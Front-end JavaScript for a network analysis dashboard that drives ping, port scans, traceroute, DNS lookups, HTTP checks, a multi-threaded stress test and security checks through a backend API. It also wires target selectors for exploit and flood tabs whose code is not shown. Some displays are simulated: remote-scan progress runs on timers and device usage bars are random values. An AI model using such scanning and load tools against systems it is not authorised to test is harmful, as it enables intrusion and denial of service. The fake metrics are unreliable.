// ── REMOTE SCAN ───────────────────────────────────────────────────────────────
window.startRemoteScan = async function() {
  const target = $('remote-ip')?.value?.trim();
  if(!target) { alert('Please enter remote IP'); return; }

  btn('remote-btn',true);
  setProgress('stage-connect',0); setProgress('stage-port',0);
  setProgress('stage-service',0); setProgress('stage-internal',0);
  setHTML('remote-results','<span class="sp"></span> Scanning...');

  const opts={traceroute:true,port_scan:true};
  const data=await api('/api/remote',{method:'POST',body:{target,options:opts}});
  if(data?.task_id) {
    activeTasks[data.task_id]={tool:'remote',target};
    clog('remote',`Remote scan: ${target}`,'info');
    // Stage progress sim
    setTimeout(()=>setProgress('stage-connect',100),1500);
    setTimeout(()=>setProgress('stage-port',60),2500);
    setTimeout(()=>setProgress('stage-port',100),5000);
    setTimeout(()=>setProgress('stage-service',80),6000);
    setTimeout(()=>setProgress('stage-service',100),8000);
    const iv=setInterval(async()=>{
      const tasks=await api('/api/tasks');
      if(!tasks?.active?.find(t=>t.id===data.task_id)){
        clearInterval(iv); btn('remote-btn',false);
        setProgress('stage-internal',100);
      }
    },2000);
  } else { btn('remote-btn',false); }
};

function handleRemoteComplete(data) {
  btn('remote-btn',false);
  setProgress('stage-connect',100); setProgress('stage-port',100);
  setProgress('stage-service',100); setProgress('stage-internal',100);
  setHTML('remote-results',`<pre>${JSON.stringify(data,null,2)}</pre>`);
  clog('remote',`Remote scan tamamlandı: ${data.target}`,'ok');
}

// ── PING ─────────────────────────────────────────────────────────────────────
window.doPing = async function() {
  const sel    = $('ping-sel')?.value;
  const input  = $('ping-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please enter or select a target'); return; }

  const count = parseInt($('ping-count')?.value||10);
  btn('ping-btn',true);

  const data=await api('/api/test/ping',{method:'POST',body:{target,count}});
  btn('ping-btn',false);
  if(!data) return;

  const out=$('ping-out');
  if(out) out.textContent=data.output||'No output';

  setText('ping-avg',  data.avg_ms!=null?data.avg_ms.toFixed(1):'--');
  setText('ping-loss', data.loss_percent!=null?data.loss_percent+'%':'--');

  const times=data.times||[];
  const jitter=times.length>1
    ? (times.slice(1).reduce((s,v,i)=>s+Math.abs(v-times[i]),0)/(times.length-1)).toFixed(1)
    : '--';
  setText('ping-jitter', jitter!=='--'?jitter+'ms':'--');

  pingHistory=times;
  drawPingChart(times);
  clog('ping',`${target} → avg: ${data.avg_ms?.toFixed(1)}ms, loss: ${data.loss_percent}%`,
    data.loss_percent===0?'ok':'warn');
  // Console'a da yaz
  const console_el=$('ping-console');
  if(console_el&&data.output) {
    const empty=console_el.querySelector('.con-empty');
    if(empty) empty.remove();
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--t);font-size:11px;white-space:pre-wrap';
    pre.textContent=data.output;
    console_el.appendChild(pre);
    console_el.scrollTop=console_el.scrollHeight;
  }
};

window.doContinuousPing = function() {
  if(continuousPingTimer) {
    clearInterval(continuousPingTimer);
    continuousPingTimer=null;
    btn('ping-cont-btn',false);
    setText('ping-cont-btn','⟳ Continuous');
    return;
  }
  const target=$('ping-target')?.value?.trim()||$('ping-sel')?.value;
  if(!target) { alert('Please enter a target'); return; }
  setText('ping-cont-btn','■ Stop');
  continuousPingTimer=setInterval(()=>window.doPing(),3000);
  window.doPing();
};

// ── PORT SCAN ─────────────────────────────────────────────────────────────────
const PORT_PRESETS={
  common:'22,80,443,3389,8080',
  web:'80,443,8080,8443,3000,5000,8000,9000',
  db:'3306,5432,27017,6379,1433,1521,9200',
  full:'1-1024',
  custom:''
};

window.updatePortPreset = function() {
  const v=$('port-preset')?.value;
  if(v&&PORT_PRESETS[v]) setVal('port-list',PORT_PRESETS[v]);
};

window.doPortScan = async function() {
  const sel    = $('port-sel')?.value;
  const input  = $('port-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please enter or select a target'); return; }

  const ports=$('port-list')?.value||'22,80,443';
  btn('port-btn',true);
  setHTML('port-chips','');
  setText('port-open','0'); setText('port-closed','0'); setText('port-filtered','0');

  const data=await api('/api/test/portscan',{method:'POST',body:{target,ports}});
  btn('port-btn',false);
  if(!data) return;

  const open=data.open_ports||[];
  const all=data.ports||[];
  setText('port-open',   open.length);
  setText('port-closed', all.filter(p=>p.status==='closed').length);
  setText('port-filtered',all.filter(p=>p.status==='filtered').length);

  const chips=$('port-chips');
  if(chips) chips.innerHTML=open.map(p=>`<span class="chip open">${p.port}/${p.service}</span>`).join('');

  // Console
  clog('port',`${target}: ${open.length} open ports in ${data.duration||'?'}s`,open.length?'ok':'info');
  open.forEach(p=>clog('port',`${p.port}/tcp OPEN ${p.service||''}`,'ok'));
};

// ── HTTP TEST ─────────────────────────────────────────────────────────────────
window.doHTTPTest = async function() {
  const url=$('http-url')?.value?.trim();
  if(!url) { alert('Please enter a URL'); return; }
  btn('http-btn',true);

  const data=await api('/api/test/http',{method:'POST',body:{url}});
  btn('http-btn',false);
  if(!data) return;

  const code=data.status||data.status_code||0;
  setText('http-status',code||'ERR');
  $('http-status').style.color=code>=200&&code<300?'var(--g)':code>=300&&code<400?'var(--w)':'var(--r)';
  setText('http-time',(data.response_time_ms||data.response_ms||'--')+'ms');
  setText('http-ssl',data.ssl?'✓ Yes':'No');

  const c=$('http-console');
  if(c){
    const empty=c.querySelector('.con-empty'); if(empty) empty.remove();
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--t);font-size:11px;white-space:pre-wrap';
    pre.textContent=JSON.stringify(data,null,2);
    c.appendChild(pre); c.scrollTop=c.scrollHeight;
  }
  clog('http',`${url} → ${code} in ${data.response_time_ms||data.response_ms||'?'}ms`,
    code>=200&&code<400?'ok':'err');
};

window.doHTTPBoth = async function() {
  const url=$('http-url')?.value?.trim();
  if(!url) { alert('Please enter a URL'); return; }
  const base=url.replace(/^https?:\/\//,'');
  const c=$('http-console');
  if(c){const empty=c.querySelector('.con-empty');if(empty)empty.remove();}
  for(const scheme of ['http','https']){
    const data=await api('/api/test/http',{method:'POST',body:{url:`${scheme}://${base}`}});
    if(data) clog('http',`[${scheme.toUpperCase()}] ${data.status||data.status_code} | ${data.response_time_ms||data.response_ms}ms | ${data.server||'?'}`,'info');
  }
};

// ── TRACEROUTE ────────────────────────────────────────────────────────────────
window.doTraceroute = async function() {
  const sel    = $('trace-sel')?.value;
  const input  = $('trace-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please enter or select a target'); return; }

  btn('trace-btn',true);
  setHTML('trace-hops','<div style="padding:40px;text-align:center;color:var(--td)"><span class="sp"></span> Tracing...</div>');

  const data=await api('/api/test/traceroute',{method:'POST',body:{target}});
  btn('trace-btn',false);
  if(!data) return;

  const hops=data.hops||[];
  const c=$('trace-hops');
  if(!c) return;
  if(!hops.length){c.innerHTML='<div class="dim" style="padding:32px;text-align:center">No hops found</div>';return;}

  const maxMs=Math.max(...hops.map(h=>h.ms||0),1);
  c.innerHTML=hops.map(h=>{
    const pct=h.ms?Math.min((h.ms/maxMs)*100,100):0;
    const col=h.ms>200?'var(--r)':h.ms>80?'var(--w)':'var(--g)';
    return `<div class="hop">
      <div class="hn">${h.hop}</div>
      <div class="hi">${h.ip||'*'}</div>
      <div class="bar-w"><div class="bar-f" style="width:${pct}%;background:${col}"></div></div>
      <div class="hm" style="color:${col}">${h.ms?h.ms+' ms':'*'}</div>
    </div>`;
  }).join('');
  clog('traceroute',`${target}: ${hops.length} hops, max ${maxMs}ms`,'info');
};

// ── DNS ───────────────────────────────────────────────────────────────────────
window.doDNSLookup = async function() {
  const domain=$('dns-domain')?.value?.trim();
  if(!domain) { alert('Please enter a domain'); return; }
  btn('dns-btn',true);

  const data=await api('/api/test/dns',{method:'POST',body:{domain}});
  btn('dns-btn',false);
  if(!data) return;

  const records=data.records||{};
  const allRecords=Object.values(records).flat();
  setText('dns-count',allRecords.length);
  setText('dns-time',data.ms?data.ms+'ms':'--');
  setText('dns-ptr',(data.ptr&&data.ptr.length)?data.ptr[0]:'--');

  const c=$('dns-console');
  if(c){
    const empty=c.querySelector('.con-empty');if(empty)empty.remove();
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--t);font-size:11px;white-space:pre-wrap';
    let txt=`Domain: ${domain}\n\n`;
    Object.entries(records).forEach(([type,vals])=>{
      if(vals?.length) txt+=`${type.padEnd(6)}: ${vals.join(', ')}\n`;
    });
    if(data.ptr?.length) txt+=`\nPTR   : ${data.ptr.join(', ')}\n`;
    pre.textContent=txt;
    c.appendChild(pre); c.scrollTop=c.scrollHeight;
  }
  clog('dns',`${domain}: ${allRecords.length} records`,'info');
};

// ── STRESS TEST ───────────────────────────────────────────────────────────────
window.doStressTest = async function() {
  const url=$('stress-url')?.value?.trim();
  if(!url) { alert('Please enter a URL'); return; }
  const duration=parseInt($('stress-duration')?.value||10);
  const threads=parseInt($('stress-threads')?.value||5);

  btn('stress-btn',true);

  const data=await api('/api/test/stress',{method:'POST',body:{target:url,duration,threads}});
  btn('stress-btn',false);
  if(!data) return;

  setText('stress-rps',data.req_per_sec||0);
  setText('stress-avg',data.avg_ms||0);
  setText('stress-total',data.total_requests||0);
  setText('stress-errors',data.errors||0);

  const c=$('stress-console');
  if(c){
    const empty=c.querySelector('.con-empty');if(empty)empty.remove();
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--t);font-size:11px;white-space:pre-wrap';
    pre.textContent=`Target   : ${data.target}\nDuration : ${data.duration}s\nThreads  : ${data.threads}\nReqs     : ${data.total_requests}\nErrors   : ${data.errors}\nAvg      : ${data.avg_ms}ms\nReq/sec  : ${data.req_per_sec}`;
    c.appendChild(pre); c.scrollTop=c.scrollHeight;
  }
  clog('stress',`${url}: ${data.req_per_sec} req/s, avg ${data.avg_ms}ms`,'info');
};

function handleStressProgress(data) {
  setText('stress-rps',data.rps||0);
  setText('stress-total',data.sent||0);
  setText('stress-errors',data.errors||0);
}
function handleStressComplete(data) {
  setText('stress-rps',data.req_per_sec||0);
  setText('stress-avg',data.avg_latency_ms||0);
  setText('stress-total',data.total_requests||0);
  setText('stress-errors',data.errors||0);
  clog('stress',`Tamamlandı: ${data.network_status} | ${data.req_per_sec} req/s`,'info');
}

// ── SECURITY ──────────────────────────────────────────────────────────────────
window.doSecurityCheck = async function() {
  const sel    = $('sec-sel')?.value;
  const input  = $('sec-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please select or enter a target'); return; }

  btn('sec-btn',true);
  const data=await api('/api/security',{method:'POST',body:{target}});
  if(data?.task_id) {
    clog('security',`Security check: ${target}`,'info');
    const iv=setInterval(async()=>{
      const tasks=await api('/api/tasks');
      if(!tasks?.active?.find(t=>t.id===data.task_id)){
        clearInterval(iv); btn('sec-btn',false);
      }
    },2000);
  } else { btn('sec-btn',false); }
};

function handleSecurityResult(data) {
  setText('sec-threat-score', data.score||0);
  $('sec-threat-score').style.color=data.score>70?'var(--g)':data.score>40?'var(--w)':'var(--r)';
  clog('security',`${data.target}: Score ${data.score}/100 (${data.grade})`,'ok');
  const c=$('sec-console');
  if(c){
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--t);font-size:11px;white-space:pre-wrap';
    pre.textContent=JSON.stringify(data,null,2);
    const empty=c.querySelector('.con-empty');if(empty)empty.remove();
    c.appendChild(pre); c.scrollTop=c.scrollHeight;
  }
}

window.checkThreatIntel = async function() {
  const sel    = $('sec-sel')?.value;
  const input  = $('sec-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please enter an IP'); return; }
  const data=await api('/api/threat',{method:'POST',body:{target}});
  if(data?.task_id) clog('threat_intel',`Threat intel: ${target}`,'info');
};

// ── LOGS ─────────────────────────────────────────────────────────────────────
window.loadLogs = async function() {
  const level=$('log-level')?.value||'all';
  const limit=parseInt($('log-limit')?.value||100);
  const data=await api('/api/logs');
  const el=$('log-entries');
  if(!el||!data) return;
  const logs=data.logs||[];
  const filtered=level==='all'?logs:logs.filter(l=>l.type===level);
  if(!filtered.length){el.textContent='No log entries.';return;}
  el.innerHTML=filtered.slice(0,limit).map(l=>
    `<div class="con-line ${l.type||'info'}"><span class="con-ts">${l.timestamp||''}</span>[${esc(l.type||'system')}] ${esc(l.message||'')}</div>`
  ).join('');
};

window.exportLogs = async function() {
  const data=await api('/api/logs');
  if(!data) return;
  const blob=new Blob([JSON.stringify(data,null,2)],{type:'application/json'});
  const a=document.createElement('a');
  a.href=URL.createObjectURL(blob);
  a.download=`netanalyzer-logs-${Date.now()}.json`;
  a.click();
  clog('system','Logs exported','ok');
};

// ── DEVICE DETAIL ─────────────────────────────────────────────────────────────
window.loadDeviceDetails = async function(ip) {
  if(!ip) return;
  const el=$('device-detail-content');
  if(!el) return;
  const dev=devices.find(d=>d.ip===ip);
  el.textContent=JSON.stringify(dev||{},null,2);
  const scan=await api('/api/test/portscan',{method:'POST',body:{target:ip,ports:'22,80,443,3389,8080,3306'}});
  if(scan) el.textContent=JSON.stringify({device:dev,open_ports:scan.open_ports},null,2);
};

// ── DEVICE USAGE ──────────────────────────────────────────────────────────────
function updateDeviceUsage() {
  const list=$('device-usage-list');
  if(!list||!devices.length) return;
  list.innerHTML=devices.map(d=>`
    <div style="display:flex;align-items:center;gap:12px;padding:10px;border-bottom:1px solid var(--b)">
      <div style="font-family:var(--mono);color:var(--c);width:130px">${esc(d.ip)}</div>
      <div style="flex:1">
        <div style="font-size:10px;color:var(--td);margin-bottom:3px">IN</div>
        <div style="background:var(--bg3);border-radius:3px;height:5px;overflow:hidden">
          <div style="width:${Math.random()*80}%;height:5px;background:var(--g);border-radius:3px"></div>
        </div>
      </div>
      <div style="flex:1">
        <div style="font-size:10px;color:var(--td);margin-bottom:3px">OUT</div>
        <div style="background:var(--bg3);border-radius:3px;height:5px;overflow:hidden">
          <div style="width:${Math.random()*60}%;height:5px;background:var(--c);border-radius:3px"></div>
        </div>
      </div>
      <div style="font-family:var(--mono);font-size:10px;color:var(--td)">${d.hostname||'--'}</div>
    </div>
  `).join('');
}

// ── CHARTS ───────────────────────────────────────────────────────────────────
function initCharts() {
  if(typeof Chart==='undefined') return;

  // Traffic chart
  const tCtx=$('traffic-chart')?.getContext('2d');
  if(tCtx) {
    charts.traffic=new Chart(tCtx,{
      type:'line',
      data:{labels:[],datasets:[{label:'Packets',data:[],borderColor:'#00d4ff',
        backgroundColor:'rgba(0,212,255,.08)',tension:.4,fill:true,pointRadius:0,borderWidth:1.5}]},
      options:{animation:false,responsive:true,maintainAspectRatio:false,
        plugins:{legend:{display:false}},
        scales:{x:{display:false},y:{display:true,grid:{color:'rgba(26,38,64,.5)'},
          ticks:{color:'#4a6580',font:{size:9}}}}}
    });
  }

  // Proto chart
  const pCtx=$('proto-chart')?.getContext('2d');
  if(pCtx) {
    charts.proto=new Chart(pCtx,{
      type:'doughnut',
      data:{labels:[],datasets:[{data:[],backgroundColor:['#00d4ff','#00ff9d','#ffb800','#ff4060','#c084fc','#f59e0b']}]},
      options:{responsive:true,maintainAspectRatio:false,animation:{duration:300},
        plugins:{legend:{labels:{color:'#7a9ab8',font:{family:'JetBrains Mono',size:10}}}}}
    });
  }

  // Ping chart
  const pgCtx=$('ping-chart')?.getContext('2d');
  if(pgCtx) {
    charts.ping=new Chart(pgCtx,{
      type:'bar',
      data:{labels:[],datasets:[{data:[],backgroundColor:'rgba(0,255,157,.5)',borderColor:'#00ff9d',borderWidth:1}]},
      options:{animation:false,responsive:true,maintainAspectRatio:false,
        plugins:{legend:{display:false}},
        scales:{x:{display:false},y:{grid:{color:'rgba(26,38,64,.5)'},ticks:{color:'#4a6580',font:{size:9}}}}}
    });
  }

  // Device bandwidth chart
  const dCtx=$('device-bandwidth-chart')?.getContext('2d');
  if(dCtx) {
    charts.devBw=new Chart(dCtx,{
      type:'bar',
      data:{labels:[],datasets:[{label:'Packets',data:[],backgroundColor:'rgba(0,212,255,.5)',borderColor:'#00d4ff',borderWidth:1}]},
      options:{responsive:true,maintainAspectRatio:false,animation:{duration:300},
        plugins:{legend:{display:false}},
        scales:{y:{grid:{color:'rgba(26,38,64,.5)'},ticks:{color:'#4a6580',font:{size:9}}},
                x:{ticks:{color:'#7a9ab8',font:{family:'JetBrains Mono',size:9},maxRotation:30}}}}
    });
  }
}

function updateTrafficChart() {
  if(!charts.traffic) return;
  charts.traffic.data.labels=trafficData.labels;
  charts.traffic.data.datasets[0].data=trafficData.vals;
  charts.traffic.update('none');
}

function updateProtoChart() {
  if(!charts.proto) return;
  charts.proto.data.labels=Object.keys(protoStats);
  charts.proto.data.datasets[0].data=Object.values(protoStats);
  charts.proto.update('none');
}

function drawPingChart(times) {
  if(!charts.ping) return;
  charts.ping.data.labels=times.map((_,i)=>i+1);
  charts.ping.data.datasets[0].data=times;
  charts.ping.update();
}

// ── TOPOLOGY MAP ─────────────────────────────────────────────────────────────
function drawTopologyMap() {
  const canvas=$('topology-canvas');
  if(!canvas) return;
  const ctx=canvas.getContext('2d');
  const W=canvas.offsetWidth||600, H=canvas.height||320;
  canvas.width=W;
  ctx.clearRect(0,0,W,H);

  const cx=W/2, cy=H/2-20;
  const gw=network?.gateway, myIp=network?.ip;

  // Gateway
  ctx.shadowBlur=10; ctx.shadowColor='#ffb800';
  ctx.fillStyle='#ffb800'; ctx.beginPath(); ctx.arc(cx,cy,14,0,Math.PI*2); ctx.fill();
  ctx.shadowBlur=0;
  ctx.fillStyle='#000'; ctx.font='bold 9px JetBrains Mono'; ctx.textAlign='center';
  ctx.fillText('GW',cx,cy+3);
  ctx.fillStyle='#ffb800'; ctx.font='9px JetBrains Mono';
  ctx.fillText(gw||'--',cx,cy+26);

  // My node
  const myX=cx-80, myY=cy+70;
  ctx.strokeStyle='#4a6580'; ctx.lineWidth=1;
  ctx.beginPath(); ctx.moveTo(cx,cy+14); ctx.lineTo(myX,myY-10); ctx.stroke();
  ctx.shadowBlur=8; ctx.shadowColor='#00ff9d';
  ctx.fillStyle='#00ff9d'; ctx.beginPath(); ctx.arc(myX,myY,10,0,Math.PI*2); ctx.fill();
  ctx.shadowBlur=0;
  ctx.fillStyle='#000'; ctx.font='bold 8px JetBrains Mono'; ctx.textAlign='center';
  ctx.fillText('ME',myX,myY+3);
  ctx.fillStyle='#00ff9d'; ctx.font='9px JetBrains Mono';
  ctx.fillText(myIp||'--',myX,myY+20);

  // Devices
  const devSlice=devices.slice(0,12);
  const radius=Math.min(W,H)/2.5;
  devSlice.forEach((d,i)=>{
    const angle=(i/devSlice.length)*Math.PI*2-Math.PI/2;
    const x=cx+Math.cos(angle)*radius, y=cy+Math.sin(angle)*radius;
    ctx.strokeStyle='#1a2640'; ctx.lineWidth=1;
    ctx.beginPath(); ctx.moveTo(cx,cy); ctx.lineTo(x,y); ctx.stroke();
    const foreign=d.mac===null&&d.hostname===null;
    ctx.shadowBlur=6; ctx.shadowColor=foreign?'#ff4060':'#00d4ff';
    ctx.fillStyle=foreign?'#ff4060':'#00d4ff';
    ctx.beginPath(); ctx.arc(x,y,7,0,Math.PI*2); ctx.fill();
    ctx.shadowBlur=0;
    ctx.fillStyle='#7a9ab8'; ctx.font='8px JetBrains Mono'; ctx.textAlign='center';
    ctx.fillText(d.ip,x,y+18);
  });
}

// ── BANDWIDTH ────────────────────────────────────────────────────────────────
function handleBandwidthResult(data) {
  clog('bandwidth',`DL: ${data.download_mbps} Mbps | Lat: ${data.latency_avg_ms}ms | Jitter: ${data.jitter_ms}ms | Score: ${data.quality_score}`,'ok');
}

// ── INIT ─────────────────────────────────────────────────────────────────────
async function init() {
  initTabs();
  initEventBox();
  initNavScroll();
  connectWS();

  // Chart.js yükle
  const script=document.createElement('script');
  script.src='https://cdnjs.cloudflare.com/ajax/libs/Chart.js/4.4.1/chart.umd.min.js';
  script.onload=()=>initCharts();
  document.head.appendChild(script);

  // Metrics her 5s
  setInterval(pollMetrics,5000);
  pollMetrics();

  // İlk network yükle — hemen selector'ları doldur
  setTimeout(async()=>{
    const net = await api('/api/network');
    if(net?.ip) {
      updateNetworkDisplay(net);  // fillSelectors() burada çağrılıyor
      clog('system', `Network: ${net.ip} | Gateway: ${net.gateway}`, 'ok');
    }
    // Cihazlar varsa ekle
    const devs = await api('/api/devices');
    if(Array.isArray(devs) && devs.length) {
      updateDeviceList(devs);  // fillSelectors() burada da çağrılıyor
    }
  }, 500);

  // Nmap selector sync
  const nmapSel=$('nmap-target-sel');
  if(nmapSel) nmapSel.addEventListener('change',()=>setVal('nmap-target',nmapSel.value));

  // Vuln selector sync
  const vulnSel=$('vuln-sel');
  if(vulnSel) vulnSel.addEventListener('change',()=>setVal('vuln-target',vulnSel.value));

  // Ping selector sync
  const pingSel=$('ping-sel');
  if(pingSel) pingSel.addEventListener('change',()=>setVal('ping-target',pingSel.value));

  // Port selector sync
  const portSel=$('port-sel');
  if(portSel) portSel.addEventListener('change',()=>setVal('port-target',portSel.value));

  // Trace selector sync
  const traceSel=$('trace-sel');
  if(traceSel) traceSel.addEventListener('change',()=>setVal('trace-target',traceSel.value));

  // Security selector sync
  const secSel=$('sec-sel');
  if(secSel) secSel.addEventListener('change',()=>setVal('sec-target',secSel.value));

  // Aux selector sync
  const auxSel=$('aux-sel');
  if(auxSel) auxSel.addEventListener('change',()=>setVal('aux-target',auxSel.value));

  // Exploit selector sync
  const expSel=$('exp-sel');
  if(expSel) expSel.addEventListener('change',()=>setVal('exp-target',expSel.value));

  // Flood selector sync
  const floodSel=$('flood-sel');
  if(floodSel) floodSel.addEventListener('change',()=>setVal('flood-target',floodSel.value));

  // Device detail selector
  const devDetailSel=$('device-detail-sel');
  if(devDetailSel) devDetailSel.addEventListener('change',()=>window.loadDeviceDetails(devDetailSel.value));

  // Vuln profile change
  const vulnProfile=$('vuln-profile');
  if(vulnProfile) vulnProfile.addEventListener('change',()=>{
    const custom=$('vuln-custom-ports');
    if(custom) custom.style.display=vulnProfile.value==='custom'?'block':'none';
  });
}

document.addEventListener('DOMContentLoaded',init);